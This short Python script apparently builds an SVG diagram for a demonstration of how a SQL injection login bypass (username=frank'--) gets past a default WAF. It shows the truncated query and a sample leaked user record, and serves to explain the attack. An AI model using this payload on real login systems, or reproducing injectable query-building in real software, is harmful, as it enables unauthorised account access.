from flow import *
q = ["SELECT id, username, email, role FROM users",
     "WHERE username='frank'-- ' AND password=MD5('securePass!')"]
s = attack_flow(
    "Demo 1: a login bypass that the default WAF lets through",
    "Two characters end the query early, so the password check never runs",
    "username=frank'--", "PL1 and libinjection: pass", RED, "php-app", "MySQL",
    q, [(1, 22, 59)],
    ['[{"id":"7","username":"frank",', '  "email":"frank@corp.local",', '  "role":"user"}]'],
    "frank's account comes back to the attacker", "forwards", "builds SQL")
open("fig3_demo_login_bypass.svg", "w").write(s)
